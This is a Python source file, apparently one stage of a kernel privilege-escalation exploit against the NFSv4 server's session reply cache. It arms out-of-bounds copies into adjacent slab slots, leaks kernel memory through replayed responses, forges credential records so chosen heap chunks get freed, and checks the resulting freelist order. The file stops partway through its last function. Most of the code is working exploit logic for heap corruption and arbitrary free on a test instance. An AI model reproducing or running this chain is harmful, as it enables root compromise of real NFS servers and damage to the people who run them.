#!/usr/bin/env python3
"""zg_zero_oracle.py -- the last two zero-oracle gates on inst-2 (port 2224).

Owner: inst-2 only.  New file; nothing here writes to inst-1.

Three questions, all answered from a *replay* leak (kcore is only the
instrument's ground truth, never the decision):

V1  leak-only verification of the 3-forge vehicle.
    Diagnosis of rate_kestrel_q3lv*: the leak variant armed a writer picked
    by "most slots above" without the anchor rule and without resyncing the
    successor's seqid, so the replay used the *pre-arm* seqid, no blob came
    back, and the retry loop left armed slots behind -> "unsafe vehicle
    [(n,'gi')]".  Fix: one anchor writer w with addr(w) <= min(victim)-0xC0
    whose successor t = w+0x60 is a live vehicle slot that is neither a
    victim nor a forge source; mark-then-arm (only mark-proven writers are
    armed); all slots primed first (AUTH_NULL cachethis=0 empty tag, then
    AUTH_UNIX cachethis=0); every seqid an OOB copy wrote is resynced; a
    disarm is always followed by a re-prime.

V2  split spray with a per-target verdict taken from the leak
    (ours_ok / ours_live / ours_freed / foreign), >=64 OPENs per target,
    re-leak every 8, repair only ours_live, never kfree twice.

V3  alternative free path for S/T: each of S and T is released through its
    OWN owner slot with a 2-op compound (SEQUENCE + PUTFH, empty tag, so
    datalen=0 and no OOB copy) instead of a forge; A keeps the one-op
    DESTROY, so the LIFO head stays A.

Geometry (measured; SPEC2.md, aimed_inst1_facts.log):
  slot stride 0x60; cred at +8; sl_datalen +0x40; sl_data +0x47
  OOB copy: `datalen` bytes at w+0x47, so tag[k] lands at Succ+7+k and the
  copy spans [Succ-0x19, Succ-0x19+datalen)
  datalen = 68 (21 B tag) / 88 (42 B tag) / 100 (64 B tag, maxresp_cached)
  arm copy 100 B ends at Succ+0x4A < Succ+0x60: the chunk after Succ is
  never touched.
  blob[o] == Succ+0x47+o, so a slot at Succ+0x60*k has its record at blob
  offset 0x60*k-0x47 (== 0x19 mod 0x60).
"""
import argparse
import collections
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

import watch_agent as W                                          # noqa: E402
import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import rate_kestrel as RK                                        # noqa: E402

SLOT, CHUNK = 0x60, 0x40
DATALEN = 4096
GROUP_INFO = 0xFFFFFE0000000008
REPLAY_CACHE = 0xFA2A0000        # nfserr_replay_cache (0x00002AFA) as the
                                 # little-endian u32 P.read_slot returns
MARKSEQ = 0x00532700             # sl_seqid an OOB copy leaves for a 42 B tag
FUID = 0xF0000000                # forge witness: cr_uid = FUID | dst index
VUID = 0x6000                    # vehicle uid base counter
NG = 14
ARM_FLAGS = 0x0E                 # INITIALIZED|CACHETHIS|CACHED

L = RK.L


def _js(o):
    if isinstance(o, (bytes, bytearray)):
        return bytes(o).hex()
    return repr(o)


# ------------------------------------------------------------------ slot view
def fld(x):
    if "i" not in x:
        x = dict(x, i=-1, off=x["addr"] & 0xFFF)
    return dict(i=x["i"], addr="%#x" % x["addr"], off="%#x" % x["off"],
                seqid="%#x" % x["seqid"], st="%#x" % x["status"],
                uid="%#x" % x["uid"], gid="%#x" % x["gid"],
                gi="%#x" % x["gi"], flv=x["flavor"], raw="%#x" % x["rawp"],
                prin="%#x" % x["prin"], targ="%#x" % x["targ"],
                gss="%#x" % x["gss"], dl=x["datalen"], op=x["opcnt"],
                fl="%#x" % x["flags"])


def slot_state(lab, addr):
    return P.read_slot(lab.kc, addr)


def cred_ok(lab, x):
    """Destroy-safe cred: gi is 0 or a live group_info we may put."""
    if x["gi"] == 0:
        return True
    return RK.cred_safe(lab, x)


def unsafe_slots(lab, m, skip=()):
    """Every slot that would oops (or double free) on free_svc_cred."""
    bad = []
    for x in m:
        if x["i"] in skip:
            continue
        if not cred_ok(lab, x):
            bad.append([x["i"], "gi", "%#x" % x["gi"]])
        elif x["rawp"] or x["targ"] or x["gss"]:
            bad.append([x["i"], "ptr"])
        if x["flags"] & 0x01:
            bad.append([x["i"], "inuse"])
    return bad


# --------------------------------------------------------------- the vehicle
def veh_new2(lab, n=42, uid0=0x600000):
    """Prime all n slots: AUTH_NULL cachethis=0 (empty tag) then AUTH_UNIX
    cachethis=0 with a per-slot uid and an empty gid list (kmalloc-8
    group_info, no kmalloc-64 noise).  Neither pass copies OOB."""
    ch = lab.ch
    s, mr = lab.csess(n, ngids=0, uid0=uid0, prime=False)
    if mr < n:
        raise RK.DRC("vehicle granted %d of %d slots" % (mr, n))
    a = sum(1 for i in range(n)
            if RK.st_seq(ch, s, i, b"", 0, F.AUTH_NULL) == 0)
    b = sum(1 for i in range(n)
            if RK.st_seq(ch, s, i, b"", 0, F.AUTH_UNIX,
                         (uid0 + i, [], b"z%04d" % i)) == 0)
    s.uid0 = uid0
    return s, (a, b), mr


def veh_map(lab, s):
    sess = lab.finder.find(s.sid, s.n)
    if not sess:
        raise RuntimeError("vehicle session not in kcore")
    m = P.map_slots(lab.kc, sess, s.n)
    for i, x in enumerate(m):
        x["i"] = i
    return sess, m


def pairs_of(m, lo_addr=None, gap=2, forbid=()):
    """Disjoint (src_idx, dst_idx, dst_addr) pairs with
    dst_addr = src_addr + 0x60 and dst_addr >= lo_addr."""
    by = {x["addr"]: x for x in m}
    out = []
    for x in sorted(m, key=lambda y: y["addr"]):
        d = by.get(x["addr"] + SLOT)
        if not d:
            continue
        if lo_addr is not None and d["addr"] < lo_addr:
            continue
        if x["i"] in forbid or d["i"] in forbid:
            continue
        if any(abs(d["addr"] - o[2]) < gap * SLOT for o in out):
            continue
        out.append((x["i"], d["i"], d["addr"]))
    return out


def pick_anchor(m, nvict=3, gap=2):
    """kcore-side anchor rule (the fix).

    A writer w is usable when
      * its successor t = w+0x60 is one of the vehicle's own slots,
      * there are >= nvict disjoint forge pairs with dst >= t+0xC0 (the pair
        source must not be t, an armed successor is never stored on),
      * no pair uses w or t,
      * victims are >= gap slots apart (a forge copy reaches dst+0x4A).
    Candidates are ordered by ascending writer address (deepest anchor first,
    i.e. the most slots left above it)."""
    by = {x["addr"]: x for x in m}
    cands = []
    for w in sorted(m, key=lambda y: y["addr"]):
        t = by.get(w["addr"] + SLOT)
        if not t:
            continue
        pr = pairs_of(m, lo_addr=t["addr"] + 2 * SLOT, gap=gap,
                      forbid=(w["i"], t["i"]))
        if len(pr) < nvict:
            continue
        cands.append(dict(w=w, t=t, pairs=pr[:nvict], npairs=len(pr)))
    return cands


def arm_writer(lab, s, w, t, tail=0xFA):
    """Two-store arm: corrupt_tag(4096) then a 42-byte tag with tag[0]=0xFA.
    The second store's OOB prefix is what leaves sl_status = nfserr_replay_cache
    and sl_seqid = MARKSEQ on the successor."""
    ch = lab.ch
    st1 = RK.st_seq(ch, s, w["i"], F.corrupt_tag(DATALEN), 1)
    st2 = RK.st_seq(ch, s, w["i"], F.short_tag(GROUP_INFO), 1)
    now = slot_state(lab, t["addr"])
    t.update(now)                      # the arm copy rewrote the successor:
                                       # refresh its seqid/status/cred
    ok = RK.armed_ok(now)
    return dict(st1=st1, st2=st2, armed=ok, status="%#x" % now["status"],
                replayable=ok and now["status"] == REPLAY_CACHE,
                seqid="%#x" % now["seqid"], slot=fld(now))


def disarm_writer(lab, s, w, t=None, reprime_=True):
    """64-byte disarm (gi=0, uid/gid 0xFFFFFFFE, flavor RPCSEC_GSS), then
    re-prime the successor (seqid resync first) so it holds an ordinary
    AUTH_NULL cred again."""
    ch = lab.ch
    st = RK.st_seq(ch, s, w["i"], W.Ch.disarm_tag(), 1)
    out = dict(st=st)
    if t is not None:
        now = slot_state(lab, t["addr"])
        t.update(now)
        out["succ"] = fld(now)
        out["succ_safe"] = cred_ok(lab, now)
        if reprime_:
            s.seq[t["i"]] = now["seqid"]
            out["reprime"] = RK.st_seq(ch, s, t["i"], b"", 0, F.AUTH_NULL)
            now2 = slot_state(lab, t["addr"])
            t.update(now2)
            out["succ2"] = fld(now2)
            out["succ2_safe"] = cred_ok(lab, now2)
    return out


def leak_replay(lab, s, t):
    """Replay the armed successor with its measured seqid.  Only called after
    sl_status is checked to be nfserr_replay_cache: any other status would run
    store_cache_entry and free_svc_cred() on the forged cred."""
    ch = lab.ch
    st, blob = ch.replay(s, t["i"], t["seqid"])
    if not blob or len(blob) < DATALEN:
        return dict(st=st, err="no blob",
                    n=0 if not blob else len(blob),
                    full=len(ch.nf.full), q="%#x" % t["seqid"], i=t["i"])
    return dict(st=st, blob=blob[-DATALEN:], n=len(blob))


def rec_off(taddr, addr):
    """Blob offset of the slot record at `addr` when the armed successor is at
    `taddr` (None when the record is not (fully) visible)."""
    d = addr - taddr
    if d < SLOT or d > DATALEN - 0x47 - SLOT:
        return None
    return d - 0x47


def leak_fields(blob, o):
    """The destroy-relevant fields of the slot record at blob offset o."""
    if o is None or o < 0 or o + SLOT > len(blob):
        return None
    return dict(seqid=struct.unpack_from("<I", blob, o)[0],
                st=struct.unpack_from("<I", blob, o + 4)[0],
                uid=struct.unpack_from("<I", blob, o + 8)[0],
                gid=struct.unpack_from("<I", blob, o + 0xC)[0],
                gi=struct.unpack_from("<Q", blob, o + 0x10)[0],
                flv=struct.unpack_from("<I", blob, o + 0x18)[0],
                raw=struct.unpack_from("<Q", blob, o + 0x20)[0],
                prin=struct.unpack_from("<Q", blob, o + 0x28)[0],
                targ=struct.unpack_from("<Q", blob, o + 0x30)[0],
                gss=struct.unpack_from("<Q", blob, o + 0x38)[0],
                dl=struct.unpack_from("<I", blob, o + 0x40)[0],
                op=struct.unpack_from("<H", blob, o + 0x44)[0],
                fl=blob[o + 0x46])


def leak_ok(f, target, uid):
    """The 7-field zero-oracle acceptance test for one forged victim."""
    if f is None:
        return False
    return (f["prin"] == target and f["gi"] == 0 and f["raw"] == 0
            and f["targ"] == 0 and f["gss"] == 0 and f["fl"] == ARM_FLAGS
            and f["dl"] == 0 and f["uid"] == uid)


def forge_tag(dst_idx, target, taglen=64, tail=0):
    if taglen == 42:
        tg = bytearray(42)
        struct.pack_into("<I", tg, 1, FUID | dst_idx)
        struct.pack_into("<I", tg, 5, 0)
        struct.pack_into("<Q", tg, 9, 0)
        struct.pack_into("<I", tg, 0x11, 0)
        struct.pack_into("<Q", tg, 0x19, 0)
        struct.pack_into("<Q", tg, 0x21, target)
        tg[41] = tail & 0xFF
        return bytes(tg)
    return W.Ch.forge_tag(target, uid=FUID | dst_idx)


def reprime(lab, s, i, cands=None):
    """AUTH_NULL cachethis=0 store on slot i after resyncing its seqid: an OOB
    copy leaves MARKSEQ (42/64-byte tag) or 0 (64-byte disarm tag)."""
    ch = lab.ch
    if i is None:
        return None, None
    st = None
    for c in (cands or (MARKSEQ, 0, 2, 1)):
        s.seq[i] = c
        st = RK.st_seq(ch, s, i, b"", 0, F.AUTH_NULL)
        if st == 0:
            return st, c
    return st, None


def mark_discover(lab, s, skip=()):
    """Mark-then-probe.  For every slot w: a 21-byte mark (68-byte copy,
    which stops at Succ+0x2A and never reaches the kmalloc-96 freepointer at
    +0x30) then probe the unmarked slots.  A slot that answers
    SEQ_FALSE_RETRY is the marked successor.  This is the only oracle the
    chain has for "the chunk after w is one of my slots"."""
    ch = lab.ch
    hit, succ, prov, marks = set(), {}, [], {}
    for w in range(s.n):
        if w in skip:
            continue
        marks[w] = RK.st_seq(ch, s, w, W.Ch.mark_tag(), 1)
        t0 = time.time()
        new = [k for k in range(s.n)
               if k != w and k not in hit and ch.probe(s, k) == 10076]
        if len(new) == 1:
            succ[w] = new[0]
            hit.add(new[0])
        elif new:
            prov.append((w, new))
    return dict(succ=succ, marked=sorted(hit), marks=marks, prov=prov,
                secs=round(time.time() - t0, 2) if marks else 0.0)


def chain_order(succ):
    """Deepest chain first: a writer that is nobody's successor heads a chain
    and is likely the lowest-address slot of it."""
    pred = dict((v, k) for k, v in succ.items())
    depth = {}

    def dep(w):
        if w in depth:
            return depth[w]
        n, cur, seen = 0, w, set()
        while cur in succ and cur not in seen:
            seen.add(cur)
            cur = succ[cur]
            n += 1
        depth[w] = n
        return n
    heads = [w for w in succ if w not in pred]
    rest = [w for w in succ if w in pred]
    heads.sort(key=lambda w: -dep(w))
    rest.sort(key=lambda w: -dep(w))
    return heads + rest


def leak_replay_idx(lab, s, k, cands=(MARKSEQ, 0)):
    """Replay slot k trying both seqids an OOB copy can leave.  A wrong value
    is a no-op (SEQ_MISORDERED): only the true one reaches replay_cache."""
    ch = lab.ch
    last = None
    for q in cands:
        st, blob = ch.replay(s, k, q)
        if blob and len(blob) >= DATALEN:
            return dict(st=st, q=q, blob=blob[-DATALEN:], n=len(blob))
        last = dict(st=st, q=q, n=0 if not blob else len(blob),
                    full=len(ch.nf.full))
    return dict(err="no blob", **(last or {}))


def blob_pairs(blob, uid0, n):
    """(src_idx, dst_idx, dst_off) for every address-adjacent slot pair that
    is visible in the leak; dst_off >= 0x79 keeps the destination at least
    two slots above the armed successor (address(w) <= min(victim)-0xC0)."""
    recs = {}
    for j in range(0, 68):
        o = 0x19 + SLOT * j
        if o + SLOT > len(blob):
            break
        f = leak_fields(blob, o)
        idx = f["uid"] - uid0
        if 0 <= idx < n and f["flv"] == 1:
            recs[o] = idx
    out = []
    for o in sorted(recs):
        if (o + SLOT) in recs and o + SLOT >= 0x19 + SLOT:
            out.append((recs[o], recs[o + SLOT], o + SLOT))
    return out, recs


def select_anchor_leak(lab, s, nvict=3, gap=2, max_try=8, m=None,
                       verbose=False):
    """Zero-oracle anchor selection.

    1. mark-then-probe every slot  -> succ table (which writers have a live
       vehicle slot as successor) and, per RULE 3, re-prime every marked
       successor;
    2. order the mark-proven writers, deepest chain first;
    3. arm a candidate, replay it (seqid resync by trying both), and let the
       LEAK decide whether the anchor is low enough: the blob must show >=
       nvict disjoint pairs whose destination sits at least 0xC0 above the
       armed successor.
    Returns with the accepted arm in place (and the blob that proved it)."""
    disc = mark_discover(lab, s)
    succ = disc["succ"]
    out = dict(succ=dict((str(k), v) for k, v in succ.items()),
               nsucc=len(succ), marked=len(disc["marked"]),
               ambiguous=disc["prov"][:4], mark_missing=[
                   w for w in range(s.n) if w not in succ])
    if not succ:
        out["err"] = "no mark-proven successor"
        return None
    for k in succ.values():
        reprime(lab, s, k)
    order = chain_order(succ)
    out["order"] = order[:max_try + 4]
    by_i = ({x["i"]: x for x in m} if m else {})
    tries = []
    for w in order[:max_try]:
        t = succ[w]
        ar = arm_writer(lab, s, by_i.get(w) or dict(addr=0, i=w),
                        by_i.get(t) or dict(addr=0, i=t))
        rp = leak_replay_idx(lab, s, t)
        rec = dict(w=w, t=t, st1=ar["st1"], st2=ar["st2"],
                   armed=ar["armed"], status=ar["status"], st=rp.get("st"),
                   q="%#x" % rp["q"] if rp.get("q") is not None else None,
                   n=rp.get("n"))
        tries.append(rec)
        if "err" in rp:
            d = disarm_writer(lab, s, by_i.get(w) or dict(addr=0, i=w),
                              by_i.get(t) or dict(addr=0, i=t))
            rec["disarm"] = d["st"]
            if verbose:
                L("    anchor try w=%d t=%d: %s" % (w, t, rec))
            continue
        blob = rp["blob"]
        prs, recs = blob_pairs(blob, s.uid0, s.n)
        rec["records"] = len(recs)
        rec["pairs"] = len(prs)
        use = []
        for p in prs:
            if any(abs(p[2] - o[2]) < gap * SLOT for o in use):
                continue
            use.append(p)
        rec["usable"] = len(use)
        if len(use) < nvict:
            d = disarm_writer(lab, s, by_i.get(w) or dict(addr=0, i=w),
                              by_i.get(t) or dict(addr=0, i=t))
            rec["disarm"] = d["st"]
            if verbose:
                L("    anchor try w=%d t=%d: %s" % (w, t, rec))
            continue
        out.update(tries=tries, w=w, t=t, blob=blob, recs=recs,
                   pairs=use[:nvict], replay=dict(st=rp["st"], q="%#x" % rp["q"]),
                   ok=True)
        return out
    out.update(tries=tries, err="no anchor among %d mark-proven writers"
               % min(max_try, len(order)))
    return out


def v1_trial(lab, q3, nslots=42, taglen=64, discover="kcore",
             verbose=False, do_destroy=True, max_try=8):
    t0 = time.time()
    out = dict(nslots=nslots, taglen=taglen)
    r0 = lab.rpc
    b = None
    tries = []
    for k in range(10):
        b = RK.bait_triple(lab)
        tries.append(None if b is None else (b.get("run"), b.get("ok")))
        if b and b.get("ok"):
            break
    out["bait_tries"] = tries
    if not b or not b.get("ok"):
        out["err"] = "no bait run>=3"
        return out
    A, S, T = b["A"], b["S"], b["T"]
    tgt = dict(T=T, S=S, A=A)
    out["bait"] = dict(ok=True, run=b["run"], page="%#x" % b["page"],
                       owners=b["owners"])
    # ---- the vehicle
    global VUID
    VUID += 1
    try:
        s, primed, mr = veh_new2(lab, nslots, uid0=VUID * 0x100)
    except RK.DRC as exc:
        out["err"] = "vehicle: %s" % exc
        return out
    sess, m = veh_map(lab, s)
    out["vehicle"] = dict(sid=s.sid.hex(), primed=primed, mr=mr,
                          pages=dict(collections.Counter(x["page"] for x in m)))
    out["primed_ok"] = all(cred_ok(lab, x) for x in m)
    out["pre_safe"] = unsafe_slots(lab, m)
    # ---- anchor + arm + first leak
    if discover == "leak":
        sel = select_anchor_leak(lab, s, nvict=3, m=m, verbose=verbose,
                                 max_try=max_try)
        out["select"] = sel
        if not sel or not sel.get("ok"):
            out["err"] = "leak select: %s" % ((sel or {}).get("err"))
            out["post_safe"] = unsafe_slots(lab, m)
            return out
        w_i, t_i = sel["w"], sel["t"]
        blob = sel["blob"]
        pairs = sel["pairs"]
        out["anchor"] = dict(w=w_i, t=t_i, w_addr="%#x" % m[w_i]["addr"],
                             t_addr="%#x" % m[t_i]["addr"],
                             w_off="%#x" % m[w_i]["off"],
                             t_off="%#x" % m[t_i]["off"],
                             pairs=[(a, b, "%#x" % c) for a, b, c in pairs])
        ar = dict(armed=True, status="%#x" % m[t_i]["status"],
                  seqid="%#x" % m[t_i]["seqid"], from_select=True)
        out["arm"] = ar
        out["replay"] = dict(st=sel["replay"]["st"], q=sel["replay"]["q"],
                             kc_equal=(lab.kc.read(m[t_i]["addr"] + 0x47,
                                                   DATALEN) == blob))
        plan = [(a, b, c, k) for (a, b, c), k in
                zip(sorted(pairs, key=lambda z: z[1]), ("T", "S", "A"))]
        out["anchor_rule"] = all(c >= 0x19 + SLOT for _, _, c in pairs)
        out["plan"] = [(a, b, "%#x" % c, k) for a, b, c, k in plan]
        recs = {}
    else:
        cands = pick_anchor(m, nvict=3)
        out["anchors"] = [dict(w=c["w"]["i"], t=c["t"]["i"],
                               w_off="%#x" % c["w"]["off"],
                               t_off="%#x" % c["t"]["off"], pairs=c["npairs"])
                          for c in cands]
        if not cands:
            out["err"] = "no anchor (w with live successor and 3 pairs above)"
            return out
        an = cands[0]
        w, t = an["w"], an["t"]
        w_i, t_i = w["i"], t["i"]
        prs = sorted(an["pairs"], key=lambda p_: p_[1])
        plan = [(a, b, rec_off(t["addr"], c), k) for (a, b, c), k in
                zip(prs, ("T", "S", "A"))]
        out["anchor"] = dict(w=w_i, t=t_i, w_addr="%#x" % w["addr"],
                             t_addr="%#x" % t["addr"], w_off="%#x" % w["off"],
                             pairs=[(a, b, "%#x" % c) for a, b, c in prs])
        out["plan"] = [(a, b, "%#x" % c, k) for a, b, c, k in plan]
        out["anchor_rule"] = all(c >= 0x19 + SLOT for _, _, c, _ in plan)
        ar = arm_writer(lab, s, w, t)
        out["arm"] = ar
        if verbose:
            L("    arm %s" % ar)
        if not ar["replayable"]:
            d = disarm_writer(lab, s, w, t)
            out["err"] = "arm not replayable (%s)" % ar["status"]
            out["disarm"] = d
            out["post_safe"] = unsafe_slots(lab, m)
            return out
        rp = leak_replay(lab, s, t)
        if "err" in rp:
            out["replay"] = dict((k, v) for k, v in rp.items() if k != "blob")
            out["err"] = "replay: %s" % rp["err"]
            out["disarm"] = disarm_writer(lab, s, w, t)
            return out
        blob = rp["blob"]
        out["replay"] = dict(st=rp["st"], q="%#x" % t["seqid"], n=rp["n"],
                             kc_equal=(lab.kc.read(t["addr"] + 0x47, DATALEN)
                                       == blob))
        recs = {}
        for j in range(0, 68):
            o = 0x19 + SLOT * j
            if o + SLOT > len(blob):
                break
            f = leak_fields(blob, o)
            idx = f["uid"] - s.uid0
            if 0 <= idx < s.n and f["flv"] == 1:
                recs[idx] = o
        out["leak_recs"] = sorted(recs)
        out["recs_match_kcore"] = all(
            recs.get(x["i"]) == rec_off(t["addr"], x["addr"])
            for x in m if x["addr"] > t["addr"])
    # ---- forge, one pair at a time, re-leak after each
    checks = []
    for (src_i, dst_i, off, kind) in plan:
        target = tgt[kind]
        uid = FUID | dst_i
        st = RK.st_seq(lab.ch, s, src_i, forge_tag(dst_i, target, taglen), 1)
        rp2 = leak_replay_idx(lab, s, t_i)
        if "err" in rp2:
            out["err"] = "re-leak failed"
            checks.append(dict(kind=kind, st=st, err="no blob"))
            break
        blob = rp2["blob"]
        f = leak_fields(blob, off)
        ok = leak_ok(f, target, uid)
        kc = slot_state(lab, m[dst_i]["addr"])
        checks.append(dict(kind=kind, src=src_i, dst=dst_i, st=st,
                           off="%#x" % off, target="%#x" % target,
                           uid="%#x" % uid, pass_leak=ok, leak=f, kc=fld(kc),
                           kc_ok=(kc["prin"] == target and kc["gi"] == 0
                                  and kc["uid"] == uid)))
        if verbose:
            L("    forge %s src=%d dst=%d st=%d leak_ok=%s leak=%s"
              % (kind, src_i, dst_i, st, ok, f))
    out["forge"] = checks
    out["leak_vs_kcore_disagree"] = [c["kind"] for c in checks
                                     if c.get("pass_leak") and not c.get("kc_ok")]
    if len(checks) < 3 or not all(c.get("pass_leak") for c in checks):
        out["err"] = "forge not leak-verified"
        out["disarm"] = disarm_writer(lab, s, m[w_i], m[t_i])
        out["post_safe"] = unsafe_slots(lab, m)
        return out
    # ---- final leak: all three victims, 7 fields, from ONE blob
    rp3 = leak_replay_idx(lab, s, t_i)
    fin = []
    if "err" not in rp3:
        for (src_i, dst_i, off, kind) in plan:
            f = leak_fields(rp3["blob"], off)
            fin.append(dict(kind=kind, ok=leak_ok(f, tgt[kind], FUID | dst_i),
                            leak=f))
    out["final_leak"] = fin
    out["final_ok"] = bool(fin) and all(x["ok"] for x in fin)
    # ---- disarm + re-prime, then the destroy gate
    d = disarm_writer(lab, s, m[w_i], m[t_i])
    out["disarm"] = d
    victims = set(p_[1] for p_ in plan)
    out["post_safe"] = unsafe_slots(lab, m, skip=victims)
    out["victims_intact"] = [
        dict(kind=k, ok=(slot_state(lab, m[b]["addr"])["prin"] == tgt[k]))
        for (a, b, c, k) in plan]
    if not do_destroy:
        out["err"] = "stopped before DESTROY"
        return out
    if out["post_safe"] or not out["final_ok"]:
        out["err"] = "destroy gate refused (safe=%s final=%s)" % (
            out["post_safe"], out["final_ok"])
        return out
    # ---- ONE one-op DESTROY
    before = {b: lab.kc.read(m[b]["addr"], CHUNK) for (a, b, c, k) in plan}
    st = lab.ch.destroy(s.sid)
    time.sleep(0.05)
    out["destroy"] = st
    freed = {}
    for (a, b, c, kind) in plan:
        after = lab.kc.read(m[b]["addr"], CHUNK)
        ch_ = [i for i in range(CHUNK) if before[b][i] != after[i]]
        freed[kind] = dict(changed=len(ch_), fp=after[0x20:0x28].hex(),
                           first8=after[0:8].hex(), addr="%#x" % m[b]["addr"])
    out["freed"] = freed
    try:
        r1 = RK.decode_free(lab, A, S)
        r2 = RK.decode_free(lab, S, T)
        nxt = RK.freelist_next(lab, A, r1)
        nxt2 = RK.freelist_next(lab, S, r1)
        out["lifo"] = dict(rnd_match=(r1 == r2), head_is_A=(nxt == S),
                           S_to_T=(nxt2 == T))
    except (ValueError, IndexError):
        out["lifo"] = dict(err=True)
    # ---- guest health
    try:
        st2, r_, _ = lab.ch.nf.call(F.compound(b"", [
            F.sequence(lab.ch.carrier, lab.ch.carrier_seq(), 0, 0),
            F.p32(F.OP_PUTROOTFH), F.p32(F.OP_GETFH)]), F.AUTH_UNIX)
        st3, ops = F.walk(r_)
        out["healthy"] = (st3 == 0)
    except (OSError, RuntimeError) as exc:
        out["healthy"] = "exc %r" % exc
    out["ok"] = bool(out["destroy"] == 0 and out["final_ok"]
                     and not out["post_safe"]
                     and all(v["changed"] > 0 for v in freed.values())
                     and all(v["ok"] for v in out["victims_intact"])
                     and out.get("healthy") is True)
    out["rpc"] = lab.rpc - r0
    out["secs"] = round(time.time() - t0, 2)
    return out


# ------------------------------------------------------------------ modes
def mode_probe(a):
    lab = RK.Lab(a)
    q3 = RK.Q3(lab, a)
    r = v1_trial(lab, q3, nslots=a.vslots, taglen=a.taglen,
                 discover=a.discover, verbose=True,
                 do_destroy=not a.nodestroy, max_try=a.maxtry)
    L(json.dumps(r, indent=1, default=_js))
    with open(a.json, "w") as fh:
        json.dump(r, fh, indent=1, default=_js)
    return 0


def mode_v1(a):
    lab = RK.Lab(a)
    q3 = RK.Q3(lab, a)
    out = dict(trials=[], mode="v1", nslots=a.vslots, taglen=a.taglen)
    for i in range(a.n):
        try:
            r = v1_trial(lab, q3, nslots=a.vslots, taglen=a.taglen,
                         discover=a.discover, verbose=bool(a.verbose),
                         max_try=a.maxtry)
        except Exception as exc:                            # noqa: BLE001
            r = dict(err="EXC %r" % exc)
        r["i"] = i
        out["trials"].append(r)
        L("[v1 %02d] disc=%s bait=%s anchor=%s arm=%s final=%s post_safe=%s "
          "destroy=%s freed=%s lifo=%s healthy=%s err=%s %.1fs"
          % (i, (r.get("select") or {}).get("nsucc"),
             (r.get("bait") or {}).get("run"),
             (r.get("anchor") or {}).get("w"),
             (r.get("arm") or {}).get("armed"),
             r.get("final_ok"), r.get("post_safe"), r.get("destroy"),
             {k: v.get("changed") for k, v in (r.get("freed") or {}).items()},
             (r.get("lifo") or {}).get("head_is_A"),
             r.get("healthy"), r.get("err"), r.get("secs", 0)))
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1, default=_js)
    ok = sum(1 for t in out["trials"] if t.get("ok"))
    out["rate"] = dict(ok=ok, n=len(out["trials"]))
    L("[v1] %d/%d ok (%s)" % (ok, len(out["trials"]), RK.pct(ok, len(out["trials"]))))
    with open(a.json, "w") as fh:
        json.dump(out, fh, indent=1, default=_js)
    return 0



# ---------------------------------------------------------------------- V3
def gi_usage(lab, gi):
    try:
        return struct.unpack("<i", lab.kc.read(gi, 4))[0]
    except ValueError:
        return None


def owner_slot(m, gi):
    for x in m:
        if x["gi"] == gi:
            return x
    return None


def two_op_store(lab, s, i, fh, cands=None):
    """SEQUENCE(slot i, cachethis=1, empty tag) + PUTFH.

    With an empty tag the reply-cache store copies datalen = 0 bytes (measured:
    L=0 -> w.datalen=0, changed=0), so nothing goes out of bounds - but the
    store still runs free_svc_cred() on the slot's *previous* cred.  That is a
    deterministic, address-free kfree of whatever that cred points at:
      cr_group_info -> put_group_info -> groups_free -> kfree(gi) at usage 1
      cr_principal  -> kfree(principal)
    and the slot is left holding the request's own cred, so a later destroy can
    never free the same chunk twice."""
    ch = lab.ch
    tries = []
    last = dict(st=None, full=0)
    for q in (cands or [(s.seq[i] or 0) + 1, MARKSEQ + 1, 1, 2]):
        F.CRED[0] = None
        try:
            st, _r, _f = ch.nf.call(F.compound(b"", [
                F.sequence(s.sid, q, 1, i),
                F.p32(F.OP_PUTFH) + F.opaque(fh)]), F.AUTH_NULL)
        finally:
            F.CRED[0] = None
        n = len(ch.nf.full or b"")
        tries.append((q, st))
        last = dict(st=st, full=n, q=q, tries=tries)
        if st in (0, 10067, 11002):
            s.seq[i] = q
            break
    return last


def fl_walk(lab, head, rnd, limit=8):
    out, seen = [], set()
    cur = head
    while cur and len(out) < limit and cur not in seen:
        seen.add(cur)
        out.append(cur)
        try:
            cur = RK.freelist_next(lab, cur, rnd)
        except (ValueError, IndexError):
            break
        if not (0xFFFF800000000000 <= cur < 0xFFFFD00000000000):
            out.append(cur)
            break
    return out


def v3_trial(lab, q3, nslots=12, verbose=False, do_a=True):
    """V3: free S and T through their OWN owner slots (2-op SEQUENCE+PUTFH,
    empty tag) and A through ONE forge + ONE 2-op store on the forged slot.
    Free order T, S, A -> the LIFO head stays A and no session is destroyed,
    so the vehicle's own conn never enters the freelist."""
    t0 = time.time()
    out = dict(nslots=nslots)
    r0 = lab.rpc
    b = None
    for _k in range(10):
        b = RK.bait_triple(lab)
        if b and b.get("ok"):
            break
    if not b or not b.get("ok"):
        out["err"] = "no bait run>=3"
        return out
    A, S, T = b["A"], b["S"], b["T"]
    bs, bm = b["s"], b["m"]
    out["bait"] = dict(run=b["run"], page="%#x" % b["page"], A="%#x" % A,
                       S="%#x" % S, T="%#x" % T, owners=b["owners"])
    oS, oT = owner_slot(bm, S), owner_slot(bm, T)
    out["owners"] = dict(S=oS["i"] if oS else None, T=oT["i"] if oT else None)
    if not oS or not oT:
        out["err"] = "no owner slot for S/T"
        return out
    pre_use = dict(S=gi_usage(lab, S), T=gi_usage(lab, T))
    out["usage_before"] = pre_use
    pre = {k: lab.kc.read(v, CHUNK) for k, v in (("A", A), ("S", S), ("T", T))}
    # ---- the vehicle: one forge pair, used only to free A
    global VUID
    cands, m, s = [], None, None
    nveh = 0
    while do_a and not cands and nveh < 3:
        VUID += 1
        nveh += 1
        try:
            s, primed, mr = veh_new2(lab, nslots, uid0=VUID * 0x100)
        except RK.DRC as exc:
            out["err"] = "vehicle: %s" % exc
            return out
        sess, m = veh_map(lab, s)
        cands = pick_anchor(m, nvict=1)
    out["vehicle"] = dict(primed=primed, mr=mr, nveh=nveh)
    if do_a:
        if not cands:
            out["err"] = "no anchor/pair for A in %d vehicles" % nveh
            return out
        an = cands[0]
        w, t = an["w"], an["t"]
        src_i, dst_i, daddr = an["pairs"][0]
        dst = next(x for x in m if x["i"] == dst_i)
        ar = arm_writer(lab, s, w, t)
        out["arm"] = dict(armed=ar["armed"], status=ar["status"],
                          replayable=ar["replayable"], w=w["i"], t=t["i"])
        if not ar["replayable"]:
            out["err"] = "arm not replayable"
